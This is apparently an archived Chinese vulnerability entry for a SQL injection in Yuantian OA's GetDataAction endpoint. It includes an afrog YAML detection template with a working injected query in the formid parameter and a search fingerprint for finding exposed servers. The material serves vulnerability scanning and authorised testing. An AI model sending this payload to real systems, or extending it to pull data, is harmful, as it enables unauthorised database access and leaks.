---
title: 'yuantian-oa-getdata-action-sql-injection: 源天OA GetDataAction SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: yuantian oa getdata action sql injection
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yuantian-oa-getdata-action-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/tb0p0CDjZcXTHvWCpaOouSsgIxi732CMSC1qR4V1CQhu48rRCHgW5Tin5nziUIayO08MAbzB5k_VKFpDUr4PH5nYUeMEeWITvPY9Z--tmkr67WwiKuiVa8mnPteVtWD4oL4
references:
- https://github.com/MzzdToT/yuantian_sql
- https://www.amt.com.cn/article/1045.html?tab=1
- https://qkl.seebug.org/vuldb/ssvid-91536
- https://www.amt.com.cn/original/1045.html
- https://github.com/qingchenhh/qc_poc/blob/main/%E4%B8%80%E4%BA%9B%E4%B9%B1%E4%B8%83%E5%85%AB%E7%B3%9F%E7%9A%84POC.md
---

# yuantian-oa-getdata-action-sql-injection: 源天OA GetDataAction SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tb0p0CDjZcXTHvWCpaOouSsgIxi732CMSC1qR4V1CQhu48rRCHgW5Tin5nziUIayO08MAbzB5k_VKFpDUr4PH5nYUeMEeWITvPY9Z--tmkr67WwiKuiVa8mnPteVtWD4oL4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yuantian oa getdata action sql injection
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

源天OA GetDataAction 接口存在SQL注入漏洞，攻击者通过漏洞可以获取服务器数据库中的数据，造成信息泄漏body="/vmain/login.jsp"

## PoC

```yaml
id: yuantian-oa-getdata-action-sql-injection

info:
  name: 源天OA GetDataAction SQL注入漏洞
  author: zan8in
  severity: high
  description: |
    源天OA GetDataAction 接口存在SQL注入漏洞，攻击者通过漏洞可以获取服务器数据库中的数据，造成信息泄漏
    body="/vmain/login.jsp"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E6%BA%90%E5%A4%A9OA/%E6%BA%90%E5%A4%A9OA%20GetDataAction%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /ServiceAction/ServiceAction/com.velcro.base.GetDataAction?action=checkname&formid=-1%27%20OR%207063%20IN%20(SELECT%20(sys.fn_varbintohexstr(hashbytes(%27MD5%27,%271%27))))%20AND%20%27a%27=%27a
    expression: response.status == 500 && response.body.bcontains(b"'0xc4ca4238a0b923820dcc509a6f75849b'")
expression: r0()
```

独立文件：[`pocs/2025/2025_yuantian-oa-getdata-action-sql-injection-源天oa-getdataaction-sql注入漏洞.yaml`](../../pocs/2025/2025_yuantian-oa-getdata-action-sql-injection-源天oa-getdataaction-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yuantian-oa-getdata-action-sql-injection.yaml
- https://github.com/MzzdToT/yuantian_sql
- https://www.amt.com.cn/article/1045.html?tab=1
- https://qkl.seebug.org/vuldb/ssvid-91536
- https://www.amt.com.cn/original/1045.html
- https://github.com/qingchenhh/qc_poc/blob/main/%E4%B8%80%E4%BA%9B%E4%B9%B1%E4%B8%83%E5%85%AB%E7%B3%9F%E7%9A%84POC.md
